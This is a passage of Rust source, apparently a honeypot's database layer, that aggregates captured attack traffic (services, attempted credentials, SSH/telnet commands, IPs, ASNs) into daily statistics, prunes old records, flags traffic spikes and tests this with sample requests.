            "SELECT COUNT(*), COALESCE(SUM(request_size), 0), COALESCE(SUM(CASE WHEN COALESCE(is_scanner, 0) = 1 THEN 1 ELSE 0 END), 0) FROM requests WHERE timestamp >= ? AND timestamp < ?",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_one(&self.pool)
        .await?;

        if total == 0 {
            return Ok(());
        }

        let service_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT service, COUNT(*) FROM requests WHERE timestamp >= ? AND timestamp < ? GROUP BY service",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let service_counts: HashMap<&str, i64> =
            service_rows.iter().map(|(s, c)| (s.as_str(), *c)).collect();
        let service_json = serde_json::to_string(&service_counts)?;

        let country_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT country_code, COUNT(*) FROM requests WHERE timestamp >= ? AND timestamp < ? AND country_code IS NOT NULL GROUP BY country_code",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let country_counts: HashMap<&str, i64> =
            country_rows.iter().map(|(s, c)| (s.as_str(), *c)).collect();
        let country_json = serde_json::to_string(&country_counts)?;

        let path_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT http_path, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? AND http_path IS NOT NULL GROUP BY http_path ORDER BY c DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let path_counts: HashMap<&str, i64> =
            path_rows.iter().map(|(s, c)| (s.as_str(), *c)).collect();
        let path_json = serde_json::to_string(&path_counts)?;

        let cred_rows: Vec<(String, String, i64)> = sqlx::query_as(
            r#"SELECT username, password, COUNT(*) as c FROM requests
               WHERE timestamp >= ? AND timestamp < ? AND +username IS NOT NULL AND password IS NOT NULL
               GROUP BY username, password ORDER BY c DESC LIMIT 100"#,
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let cred_counts: Vec<CredentialCount> = cred_rows
            .iter()
            .map(|(u, p, c)| CredentialCount {
                u: u.clone(),
                p: p.clone(),
                c: *c,
            })
            .collect();
        let cred_json = serde_json::to_string(&cred_counts)?;

        let loc_rows: Vec<(f64, f64, i64)> = sqlx::query_as(
            r#"SELECT ROUND(latitude, 1), ROUND(longitude, 1), COUNT(*) as c
               FROM requests WHERE timestamp >= ? AND timestamp < ?
               AND latitude IS NOT NULL GROUP BY ROUND(latitude, 1), ROUND(longitude, 1)
               ORDER BY c DESC LIMIT 500"#,
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let loc_counts: Vec<LocationCount> = loc_rows
            .iter()
            .map(|(lat, lon, c)| LocationCount {
                lat: *lat,
                lon: *lon,
                c: *c,
            })
            .collect();
        let loc_json = serde_json::to_string(&loc_counts)?;

        let ip_request_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT ip, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? GROUP BY ip ORDER BY c DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let ip_request_counts: HashMap<&str, i64> = ip_request_rows
            .iter()
            .map(|(ip, c)| (ip.as_str(), *c))
            .collect();
        let ip_request_json = serde_json::to_string(&ip_request_counts)?;

        let ip_bytes_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT ip, COALESCE(SUM(request_size), 0) as bytes FROM requests WHERE timestamp >= ? AND timestamp < ? GROUP BY ip ORDER BY bytes DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let ip_bytes_counts: HashMap<&str, i64> = ip_bytes_rows
            .iter()
            .map(|(ip, b)| (ip.as_str(), *b))
            .collect();
        let ip_bytes_json = serde_json::to_string(&ip_bytes_counts)?;

        // Extended intelligence rollups
        let cmd_rows: Vec<(String,)> = sqlx::query_as(
            "SELECT payload FROM requests WHERE timestamp >= ? AND timestamp < ? AND payload IS NOT NULL AND (service = 'ssh' OR service = 'ssh-alt' OR service = 'telnet' OR service = 'telnet-alt') LIMIT 5000",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let mut cmd_map: HashMap<String, i64> = HashMap::new();
        for (hex_p,) in cmd_rows {
            if let Ok(bytes) = hex::decode(&hex_p) {
                if let Ok(text) = String::from_utf8(bytes) {
                    for line in text.lines() {
                        let cmd = line.trim();
                        if !cmd.is_empty() {
                            *cmd_map.entry(cmd.to_string()).or_insert(0) += 1;
                        }
                    }
                }
            }
        }
        let cmd_json = serde_json::to_string(&top_n_map(cmd_map, 100))?;

        let ua_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT user_agent, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? AND user_agent IS NOT NULL AND user_agent != '' GROUP BY user_agent ORDER BY c DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let ua_map: HashMap<String, i64> = ua_rows.into_iter().collect();
        let ua_json = serde_json::to_string(&ua_map)?;

        let port_rows: Vec<(i32, i64)> = sqlx::query_as(
            "SELECT port, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? AND port IS NOT NULL AND port > 0 GROUP BY port ORDER BY c DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let port_map: HashMap<String, i64> = port_rows
            .into_iter()
            .map(|(p, c)| (p.to_string(), c))
            .collect();
        let port_json = serde_json::to_string(&port_map)?;

        let tag_rows: Vec<(String, i64)> = sqlx::query_as(
            "SELECT tags, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? AND tags IS NOT NULL AND tags != '' GROUP BY tags",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let mut tag_map: HashMap<String, i64> = HashMap::new();
        for (tags_csv, c) in tag_rows {
            for t in tags_csv.split(',').filter(|s| !s.is_empty()) {
                *tag_map.entry(t.to_string()).or_insert(0) += c;
            }
        }
        let tag_json = serde_json::to_string(&top_n_map(tag_map, 100))?;

        let asn_rows: Vec<(i64, Option<String>, i64)> = sqlx::query_as(
            "SELECT asn, asn_org, COUNT(*) as c FROM requests WHERE timestamp >= ? AND timestamp < ? AND asn IS NOT NULL GROUP BY asn, asn_org ORDER BY c DESC LIMIT 100",
        )
        .bind(day_start)
        .bind(day_end)
        .fetch_all(&self.pool)
        .await?;
        let asn_map: HashMap<String, i64> = asn_rows
            .into_iter()
            .map(|(asn, org, c)| {
                let label = match org {
                    Some(o) if !o.is_empty() => format!("AS{} {}", asn, o),
                    _ => format!("AS{}", asn),
                };
                (label, c)
            })
            .collect();
        let asn_json = serde_json::to_string(&asn_map)?;

        sqlx::query(
            r#"INSERT INTO stats_daily (
                 day_bucket, total_requests, service_counts, country_counts, path_counts,
                 credential_counts, location_counts, total_bytes, ip_request_counts, ip_bytes_counts,
                 command_counts, user_agent_counts, port_counts, tag_counts, asn_counts, scanner_requests
               )
               VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
               ON CONFLICT(day_bucket) DO UPDATE SET
                 total_requests = excluded.total_requests,
                 service_counts = excluded.service_counts,
                 country_counts = excluded.country_counts,
                 path_counts = excluded.path_counts,
                 credential_counts = excluded.credential_counts,
                 location_counts = excluded.location_counts,
                 total_bytes = excluded.total_bytes,
                 ip_request_counts = excluded.ip_request_counts,
                 ip_bytes_counts = excluded.ip_bytes_counts,
                 command_counts = excluded.command_counts,
                 user_agent_counts = excluded.user_agent_counts,
                 port_counts = excluded.port_counts,
                 tag_counts = excluded.tag_counts,
                 asn_counts = excluded.asn_counts,
                 scanner_requests = excluded.scanner_requests"#,
        )
        .bind(day_bucket)
        .bind(total)
        .bind(&service_json)
        .bind(&country_json)
        .bind(&path_json)
        .bind(&cred_json)
        .bind(&loc_json)
        .bind(total_bytes)
        .bind(&ip_request_json)
        .bind(&ip_bytes_json)
        .bind(&cmd_json)
        .bind(&ua_json)
        .bind(&port_json)
        .bind(&tag_json)
        .bind(&asn_json)
        .bind(scanner_requests)
        .execute(&self.pool)
        .await?;

        Ok(())
    }

    pub async fn get_days_needing_rollup(&self) -> Result<Vec<i64>> {
        let today_start = utc_today_start(Utc::now());

        let existing_rows: Vec<(i64,)> = sqlx::query_as("SELECT day_bucket FROM stats_daily")
            .fetch_all(&self.pool)
            .await?;
        let existing: HashSet<i64> = existing_rows.into_iter().map(|(d,)| d).collect();

        let (first_ts,): (Option<i64>,) =
            sqlx::query_as("SELECT MIN(timestamp) FROM requests WHERE timestamp < ?")
                .bind(today_start)
                .fetch_one(&self.pool)
                .await?;

        let Some(first_ts) = first_ts else {
            return Ok(Vec::new());
        };

        let mut missing = Vec::new();
        let mut cursor = ts_to_day_bucket(first_ts);

        while cursor < today_start {
            if existing.contains(&cursor) {
                cursor += DAY_MS;
                continue;
            }

            let (next_ts,): (Option<i64>,) = sqlx::query_as(
                "SELECT MIN(timestamp) FROM requests WHERE timestamp >= ? AND timestamp < ?",
            )
            .bind(cursor)
            .bind(today_start)
            .fetch_one(&self.pool)
            .await?;

            let Some(next_ts) = next_ts else {
                break;
            };

            let day = ts_to_day_bucket(next_ts);
            if !existing.contains(&day) {
                missing.push(day);
            }
            cursor = day + DAY_MS;
        }

        Ok(missing)
    }

    pub async fn prune_old_requests(&self, retention_days: u32) -> Result<u64> {
        if retention_days == 0 {
            return Ok(0);
        }

        const BATCH_SIZE: i64 = 5_000;

        let today_start = utc_today_start(Utc::now());
        let cutoff_ts = today_start - (retention_days as i64) * DAY_MS;

        let unrolled_days = self.get_days_needing_rollup().await?;
        let safe_cutoff = unrolled_days
            .into_iter()
            .min()
            .map(|d| d.min(cutoff_ts))
            .unwrap_or(cutoff_ts);

        let mut total_deleted: u64 = 0;
        loop {
            let result = sqlx::query(
                "DELETE FROM requests WHERE id IN (SELECT id FROM requests WHERE timestamp < ? LIMIT ?)",
            )
            .bind(safe_cutoff)
            .bind(BATCH_SIZE)
            .execute(&self.pool)
            .await?;

            let deleted = result.rows_affected();
            total_deleted += deleted;

            if deleted < BATCH_SIZE as u64 {
                break;
            }

            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }

        // Prune old IOCs (retain at least 90 days)
        let ioc_retention = (retention_days.max(90)) as i64;
        let ioc_cutoff = today_start - ioc_retention * DAY_MS;
        let _ = sqlx::query("DELETE FROM iocs WHERE timestamp < ?")
            .bind(ioc_cutoff)
            .execute(&self.pool)
            .await;

        if total_deleted > 0 {
            let _ = sqlx::query("PRAGMA incremental_vacuum(1000)")
                .execute(&self.pool)
                .await;
        }

        Ok(total_deleted)
    }
}

// ==================== HELPER FUNCTIONS & STRUCTS ====================

fn utc_today_start(now: DateTime<Utc>) -> i64 {
    Utc.with_ymd_and_hms(now.year(), now.month(), now.day(), 0, 0, 0)
        .unwrap()
        .timestamp_millis()
}

fn ts_to_day_bucket(ts: i64) -> i64 {
    ts.div_euclid(DAY_MS) * DAY_MS
}

fn tags_to_db(tags: &[String]) -> Option<String> {
    if tags.is_empty() {
        None
    } else {
        Some(tags.join(","))
    }
}

fn db_to_tags(tags: Option<&str>) -> Vec<String> {
    tags.map(|s| {
        s.split(',')
            .map(|t| t.trim())
            .filter(|t| !t.is_empty())
            .map(|t| t.to_string())
            .collect()
    })
    .unwrap_or_default()
}

fn merge_json_map(target: &mut HashMap<String, i64>, json: Option<&str>) {
    if let Some(j) = json {
        if let Ok(map) = serde_json::from_str::<HashMap<String, i64>>(j) {
            for (k, v) in map {
                *target.entry(k).or_insert(0) += v;
            }
        }
    }
}

fn top_n_map(map: HashMap<String, i64>, n: usize) -> HashMap<String, i64> {
    let mut items: Vec<(String, i64)> = map.into_iter().collect();
    items.sort_by(|a, b| b.1.cmp(&a.1));
    items.truncate(n);
    items.into_iter().collect()
}

fn map_to_top_stats(map: HashMap<String, i64>, limit: usize) -> Vec<CountStat> {
    let mut items: Vec<CountStat> = map
        .into_iter()
        .map(|(name, count)| CountStat { name, count })
        .collect();
    items.sort_by(|a, b| b.count.cmp(&a.count));
    items.truncate(limit);
    items
}

fn top_n_keys(map: &HashMap<String, i64>, n: usize) -> Vec<String> {
    let mut pairs: Vec<(&String, &i64)> = map.iter().collect();
    pairs.sort_by(|a, b| b.1.cmp(a.1));
    pairs.into_iter().take(n).map(|(k, _)| k.clone()).collect()
}

fn compress_bucket_services(
    raw: HashMap<String, i64>,
    top_set: &HashSet<&str>,
) -> (i64, HashMap<String, i64>) {
    let mut total = 0i64;
    let mut out: HashMap<String, i64> = HashMap::new();
    for (svc, count) in raw {
        total += count;
        if top_set.contains(svc.as_str()) {
            *out.entry(svc).or_insert(0) += count;
        } else {
            *out.entry("other".to_string()).or_insert(0) += count;
        }
    }
    (total, out)
}

/// Detect wave/spike buckets across complete (non-partial) time-series points
/// using median baseline + standard-deviation guard to avoid spike self-masking.
fn annotate_spikes(points: &mut [TimeSeriesPoint]) -> SpikeSummary {
    let mut complete_values: Vec<f64> = points
        .iter()
        .filter(|p| !p.partial && p.total > 0)
        .map(|p| p.total as f64)
        .collect();

    if complete_values.len() < 3 {
        return SpikeSummary::default();
    }

    complete_values.sort_by(|a, b| a.partial_cmp(b).unwrap_or(std::cmp::Ordering::Equal));
    let n = complete_values.len();
    let median = if n % 2 == 1 {
        complete_values[n / 2]
    } else {
        (complete_values[n / 2 - 1] + complete_values[n / 2]) / 2.0
    };
    if median <= 0.0 {
        return SpikeSummary::default();
    }

    let mean = complete_values.iter().sum::<f64>() / (n as f64);
    let variance = complete_values
        .iter()
        .map(|v| {
            let d = v - mean;
            d * d
        })
        .sum::<f64>()
        / (n as f64);
    let stddev = variance.sqrt();
    let threshold = (median * 2.0).max(mean + 1.5 * stddev);

    let mut spike_count = 0usize;
    let mut peak_ts: Option<i64> = None;
    let mut peak_label: Option<String> = None;
    let mut peak_total = 0i64;
    let mut peak_mult = 0.0f64;

    for p in points.iter_mut() {
        p.baseline = (median * 10.0).round() / 10.0;
        let mult = p.total as f64 / median;
        p.multiplier = (mult * 100.0).round() / 100.0;

        if !p.partial && p.total >= 20 && (p.total as f64) >= threshold {
            p.is_spike = true;
            spike_count += 1;
            if p.total > peak_total {
                peak_total = p.total;
                peak_ts = Some(p.timestamp);
                peak_label = Some(p.label.clone());
                peak_mult = p.multiplier;
            }
        }
    }

    SpikeSummary {
        count: spike_count,
        peak_timestamp: peak_ts,
        peak_label,
        peak_total,
        peak_multiplier: peak_mult,
        baseline_avg: (median * 10.0).round() / 10.0,
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct CredentialCount {
    u: String,
    p: String,
    c: i64,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
struct LocationCount {
    lat: f64,
    lon: f64,
    c: i64,
}

#[allow(clippy::too_many_arguments)]
fn finalize_bundle(
    total: i64,
    total_bytes: i64,
    raw_scanner_requests: i64,
    services: HashMap<String, i64>,
    credentials: HashMap<(String, String), i64>,
    paths: HashMap<String, i64>,
    countries: HashMap<String, i64>,
    locations: HashMap<(i64, i64), i64>,
    ip_requests: HashMap<String, i64>,
    ip_bytes: HashMap<String, i64>,
    tags: HashMap<String, i64>,
    ports: HashMap<String, i64>,
    user_agents: HashMap<String, i64>,
    commands: HashMap<String, i64>,
    asns: HashMap<String, i64>,
    timeseries: TimeSeriesResponse,
    recent_iocs: Vec<StoredIoc>,
) -> StatsBundle {
    let total_for_pct = total as f64;
    let mut services_vec: Vec<ServiceStat> = services
        .into_iter()
        .map(|(service, count)| ServiceStat {
            service,
            count,
            percentage: if total > 0 {
                (count as f64 / total_for_pct) * 100.0
            } else {
                0.0
            },
        })
        .collect();
    services_vec.sort_by(|a, b| b.count.cmp(&a.count));

    let mut credentials_vec: Vec<CredentialStat> = credentials
        .into_iter()
        .map(|((username, password), count)| CredentialStat {
            username,
            password,
            count,
        })
        .collect();
    credentials_vec.sort_by(|a, b| b.count.cmp(&a.count));
    credentials_vec.truncate(50);

    let mut paths_vec: Vec<PathStat> = paths
        .into_iter()
        .map(|(path, count)| PathStat { path, count })
        .collect();
    paths_vec.sort_by(|a, b| b.count.cmp(&a.count));
    paths_vec.truncate(50);

    let mut countries_vec: Vec<CountryStat> = countries
        .into_iter()
        .map(|(country_code, count)| CountryStat {
            country_code,
            count,
        })
        .collect();
    countries_vec.sort_by(|a, b| b.count.cmp(&a.count));

    let mut locations_vec: Vec<LocationStat> = locations
        .into_iter()
        .map(|((lat_key, lon_key), count)| LocationStat {
            lat: lat_key as f64 / 10.0,
            lon: lon_key as f64 / 10.0,
            count,
        })
        .collect();
    locations_vec.sort_by(|a, b| b.count.cmp(&a.count));
    locations_vec.truncate(2000);

    let mut top_ips_requests: Vec<IpStat> = ip_requests
        .into_iter()
        .map(|(ip, count)| IpStat { ip, count })
        .collect();
    top_ips_requests.sort_by(|a, b| b.count.cmp(&a.count));
    top_ips_requests.truncate(25);

    let mut top_ips_bandwidth: Vec<IpStat> = ip_bytes
        .into_iter()
        .map(|(ip, count)| IpStat { ip, count })
        .collect();
    top_ips_bandwidth.sort_by(|a, b| b.count.cmp(&a.count));
    top_ips_bandwidth.truncate(25);

    let scanner_from_tags: i64 = tags
        .iter()
        .filter(|(k, _)| k.starts_with("scanner:"))
        .map(|(_, v)| *v)
        .sum();
    let scanner_requests = raw_scanner_requests.max(scanner_from_tags);

    StatsBundle {
        stats: StatsResponse {
            total,
            services: services_vec,
            credentials: credentials_vec,
            paths: paths_vec,
        },
        countries: countries_vec,
        locations: locations_vec,
        top_ips_requests,
        top_ips_bandwidth,
        total_bytes,
        timeseries,
        intelligence: IntelligenceResponse {
            tags: map_to_top_stats(tags, 25),
            ports: map_to_top_stats(ports, 25),
            user_agents: map_to_top_stats(user_agents, 25),
            commands: map_to_top_stats(commands, 25),
            asns: map_to_top_stats(asns, 25),
            scanner_requests,
            recent_iocs,
        },
    }
}

// ==================== RESPONSE TYPES ====================

#[derive(Debug, Clone, Default)]
pub struct LiveWindowAgg {
    pub total: i64,
    pub total_bytes: i64,
    pub scanner_requests: i64,
    pub services: HashMap<String, i64>,
    pub hourly_services: HashMap<i64, HashMap<String, i64>>,
    pub countries: HashMap<String, i64>,
    pub locations: HashMap<(i64, i64), i64>,
    pub credentials: HashMap<(String, String), i64>,
    pub paths: HashMap<String, i64>,
    /// Per-IP `(request_count, total_bytes)` stored once to halve memory and allocations.
    pub ip_stats: HashMap<String, (i64, i64)>,
    pub tags: HashMap<String, i64>,
    pub user_agents: HashMap<String, i64>,
    pub commands: HashMap<String, i64>,
    pub asns: HashMap<String, i64>,
}

impl LiveWindowAgg {
    /// Trim high-cardinality maps to generous top-N bounds so cloning across multi-day ranges
    /// stays tiny while preserving exactness for top-25/50/2000 outputs.
    fn compact(&mut self) {
        fn trim_map<K: Eq + std::hash::Hash>(map: &mut HashMap<K, i64>, limit: usize) {
            if map.len() <= limit {
                return;
            }
            let mut items: Vec<(K, i64)> = map.drain().collect();
            items.sort_by(|a, b| b.1.cmp(&a.1));
            items.truncate(limit);
            *map = items.into_iter().collect();
        }

        trim_map(&mut self.locations, 2000);
        trim_map(&mut self.credentials, 200);
        trim_map(&mut self.paths, 200);
        trim_map(&mut self.user_agents, 200);
        trim_map(&mut self.commands, 200);
        trim_map(&mut self.asns, 200);
        trim_map(&mut self.tags, 200);

        if self.ip_stats.len() > 200 {
            // Keep union of top 200 by requests and top 200 by bytes
            let mut by_req: Vec<(&String, i64)> =
                self.ip_stats.iter().map(|(k, v)| (k, v.0)).collect();
            by_req.sort_by(|a, b| b.1.cmp(&a.1));
            let mut by_bytes: Vec<(&String, i64)> =
                self.ip_stats.iter().map(|(k, v)| (k, v.1)).collect();
            by_bytes.sort_by(|a, b| b.1.cmp(&a.1));

            let mut keep: HashSet<String> = HashSet::with_capacity(400);
            for (k, _) in by_req.into_iter().take(200) {
                keep.insert(k.clone());
            }
            for (k, _) in by_bytes.into_iter().take(200) {
                keep.insert(k.clone());
            }
            self.ip_stats.retain(|k, _| keep.contains(k));
        }
    }

    fn take_ip_maps(&mut self) -> (HashMap<String, i64>, HashMap<String, i64>) {
        let mut reqs = HashMap::with_capacity(self.ip_stats.len());
        let mut bytes = HashMap::with_capacity(self.ip_stats.len());
        for (ip, (r, b)) in self.ip_stats.drain() {
            reqs.insert(ip.clone(), r);
            bytes.insert(ip, b);
        }
        (reqs, bytes)
    }

    fn clone_ip_maps(&self) -> (HashMap<String, i64>, HashMap<String, i64>) {
        let mut reqs = HashMap::with_capacity(self.ip_stats.len());
        let mut bytes = HashMap::with_capacity(self.ip_stats.len());
        for (ip, &(r, b)) in &self.ip_stats {
            reqs.insert(ip.clone(), r);
            bytes.insert(ip.clone(), b);
        }
        (reqs, bytes)
    }
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct StatsBundle {
    pub stats: StatsResponse,
    pub countries: Vec<CountryStat>,
    pub locations: Vec<LocationStat>,
    pub top_ips_requests: Vec<IpStat>,
    pub top_ips_bandwidth: Vec<IpStat>,
    pub total_bytes: i64,
    pub timeseries: TimeSeriesResponse,
    pub intelligence: IntelligenceResponse,
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct StatsResponse {
    pub total: i64,
    pub services: Vec<ServiceStat>,
    pub credentials: Vec<CredentialStat>,
    pub paths: Vec<PathStat>,
}

#[derive(Debug, Clone, Serialize)]
pub struct ServiceStat {
    pub service: String,
    pub count: i64,
    pub percentage: f64,
}

#[derive(Debug, Clone, Serialize)]
pub struct CredentialStat {
    pub username: String,
    pub password: String,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct PathStat {
    pub path: String,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct CountryStat {
    pub country_code: String,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct LocationStat {
    pub lat: f64,
    pub lon: f64,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct IpStat {
    pub ip: String,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct TimeSeriesPoint {
    pub timestamp: i64,
    pub label: String,
    pub total: i64,
    pub services: HashMap<String, i64>,
    pub is_spike: bool,
    pub baseline: f64,
    pub multiplier: f64,
    pub partial: bool,
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct SpikeSummary {
    pub count: usize,
    pub peak_timestamp: Option<i64>,
    pub peak_label: Option<String>,
    pub peak_total: i64,
    pub peak_multiplier: f64,
    pub baseline_avg: f64,
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct TimeSeriesResponse {
    pub granularity: String,
    pub top_services: Vec<String>,
    pub points: Vec<TimeSeriesPoint>,
    pub spikes: SpikeSummary,
}

#[derive(Debug, Clone, Serialize)]
pub struct CountStat {
    pub name: String,
    pub count: i64,
}

#[derive(Debug, Clone, Serialize)]
pub struct StoredIoc {
    pub timestamp: DateTime<Utc>,
    pub ip: String,
    pub service: String,
    pub ioc_type: String,
    pub value: String,
    pub defanged: String,
    pub context: Option<String>,
}

#[derive(Debug, Clone, Default, Serialize)]
pub struct IntelligenceResponse {
    pub tags: Vec<CountStat>,
    pub ports: Vec<CountStat>,
    pub user_agents: Vec<CountStat>,
    pub commands: Vec<CountStat>,
    pub asns: Vec<CountStat>,
    pub scanner_requests: i64,
    pub recent_iocs: Vec<StoredIoc>,
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    struct TempDb {
        path: PathBuf,
        db: Database,
    }

    impl Drop for TempDb {
        fn drop(&mut self) {
            let _ = std::fs::remove_file(&self.path);
            let _ = std::fs::remove_file(format!("{}-wal", self.path.display()));
            let _ = std::fs::remove_file(format!("{}-shm", self.path.display()));
        }
    }

    async fn setup_temp_db() -> TempDb {
        let path =
            std::env::temp_dir().join(format!("honeypot_test_{}.db", uuid::Uuid::new_v4()));
        let cfg = DatabaseConfig {
            driver: "sqlite".to_string(),
            url: path.to_string_lossy().into_owned(),
            cache_size_mb: 16,
            retention_days: 30,
        };
        let db = Database::new(&cfg).await.unwrap();
        db.run_migrations().await.unwrap();
        TempDb { path, db }
    }

    async fn insert_request(
        db: &Database,
        ts_ms: i64,
        service: &str,
        username: Option<&str>,
        password: Option<&str>,
    ) {
        sqlx::query(
            "INSERT INTO requests (timestamp, ip, service, username, password, request_size) VALUES (?, '1.2.3.4', ?, ?, ?, 10)",
        )
        .bind(ts_ms)
        .bind(service)
        .bind(username)
        .bind(password)
        .execute(&db.pool)
        .await
        .unwrap();
    }

    #[tokio::test]
    async fn test_get_days_needing_rollup_skips_existing_and_gaps() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        assert_eq!(db.get_days_needing_rollup().await.unwrap(), Vec::<i64>::new());

        let today_start = utc_today_start(Utc::now());
        let day_10 = today_start - 10 * DAY_MS;
        let day_9 = today_start - 9 * DAY_MS;
        let day_5 = today_start - 5 * DAY_MS;
        let day_2 = today_start - 2 * DAY_MS;

        insert_request(db, day_10 + 1000, "ssh", None, None).await;
        insert_request(db, day_9 + 2000, "ssh", None, None).await;
        insert_request(db, day_5 + 3000, "ssh", None, None).await;
        insert_request(db, day_2 + 4000, "ssh", None, None).await;
        insert_request(db, today_start + 1000, "ssh", None, None).await;

        for day in [day_10, day_9] {
            sqlx::query("INSERT INTO stats_daily (day_bucket, total_requests) VALUES (?, 1)")
                .bind(day)
                .execute(&db.pool)
                .await
                .unwrap();
        }

        let needing = db.get_days_needing_rollup().await.unwrap();
        assert_eq!(needing, vec![day_5, day_2]);
    }

    #[tokio::test]
    async fn test_top_credentials_raw_uses_timestamp_index_and_counts_correctly() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        let now_ms = Utc::now().timestamp_millis();
        let since_ts = now_ms - 60_000;

        insert_request(db, since_ts - 5_000, "ssh", Some("old"), Some("oldpass")).await;
        insert_request(db, since_ts + 1_000, "http", None, None).await;
        insert_request(db, since_ts + 2_000, "ssh", Some("root"), Some("123456")).await;
        insert_request(db, since_ts + 3_000, "ssh", Some("root"), Some("123456")).await;
        insert_request(db, since_ts + 4_000, "ssh", Some("admin"), Some("admin")).await;

        let top = db.get_top_credentials_raw(since_ts, 10).await.unwrap();
        assert_eq!(top.len(), 2);
        assert_eq!(top[0].username, "root");
        assert_eq!(top[0].password, "123456");
        assert_eq!(top[0].count, 2);
        assert_eq!(top[1].username, "admin");
        assert_eq!(top[1].password, "admin");
        assert_eq!(top[1].count, 1);

        let plan_rows: Vec<(i64, i64, i64, String)> = sqlx::query_as(
            r#"
            EXPLAIN QUERY PLAN
            SELECT username, password, COUNT(*) as count
            FROM requests
            WHERE timestamp >= ? AND +username IS NOT NULL AND password IS NOT NULL
            GROUP BY username, password
            ORDER BY count DESC
            LIMIT ?
            "#,
        )
        .bind(since_ts)
        .bind(10_i32)
        .fetch_all(&db.pool)
        .await
        .unwrap();

        let plan_text = plan_rows
            .into_iter()
            .map(|(_, _, _, detail)| detail)
            .collect::<Vec<_>>()
            .join(" | ");

        assert!(
            !plan_text.contains("idx_credentials"),
            "Query plan should not use idx_credentials: {}",
            plan_text
        );
        assert!(
            plan_text.contains("timestamp"),
            "Query plan should filter using a timestamp index: {}",
            plan_text
        );
    }

    #[tokio::test]
    async fn test_prune_old_requests_respects_rollup_and_preserves_total_count() {
        let tmp = setup_temp_db().await;
        let db = &tmp.db;

        assert_eq!(db.get_total_count().await.unwrap(), 0);

        let today_start = utc_today_start(Utc::now());
        let day_40 = today_start - 40 * DAY_MS;
        let day_35 = today_start - 35 * DAY_MS;
        let day_5 = today_start - 5 * DAY_MS;

        insert_request(db, day_40 + 1000, "ssh", None, None).await;
        insert_request(db, day_35 + 1000, "ssh", None, None).await;
        insert_request(db, day_5 + 1000, "ssh", None, None).await;
        assert_eq!(db.get_total_count().await.unwrap(), 3);

        assert_eq!(db.prune_old_requests(0).await.unwrap(), 0);
        assert_eq!(db.prune_old_requests(30).await.unwrap(), 0);

        db.aggregate_day(day_40).await.unwrap();
        assert_eq!(db.prune_old_requests(30).await.unwrap(), 1);

        db.aggregate_day(day_35).await.unwrap();
        assert_eq!(db.prune_old_requests(30).await.unwrap(), 1);

        db.aggregate_day(day_5).await.unwrap();
        assert_eq!(db.prune_old_requests(1).await.unwrap(), 1);
        let (remaining,): (i64,) = sqlx::query_as("SELECT COUNT(*) FROM requests")
            .fetch_one(&db.pool)
            .await
            .unwrap();
        assert_eq!(remaining, 0);
        assert_eq!(db.get_total_count().await.unwrap(), 3);
    }

    #[tokio::test]
    async fn test_migrations_idempotent_on_legacy_schema() {
        let path =
            std::env::temp_dir().join(format!("honeypot_legacy_{}.db", uuid::Uuid::new_v4()));
        let cfg = DatabaseConfig {
            driver: "sqlite".to_string(),
            url: path.to_string_lossy().into_owned(),
            cache_size_mb: 16,
            retention_days: 30,
        };
        let db = Database::new(&cfg).await.unwrap();

        // Create legacy schema without new columns
        sqlx::query(
            "CREATE TABLE requests (id INTEGER PRIMARY KEY AUTOINCREMENT, timestamp BIGINT NOT NULL, ip TEXT NOT NULL, country_code TEXT, latitude REAL, longitude REAL, service TEXT NOT NULL, port INTEGER, request TEXT, payload TEXT, http_path TEXT, username TEXT, password TEXT, user_agent TEXT, request_size INTEGER DEFAULT 0)"
        ).execute(&db.pool).await.unwrap();
        sqlx::query(
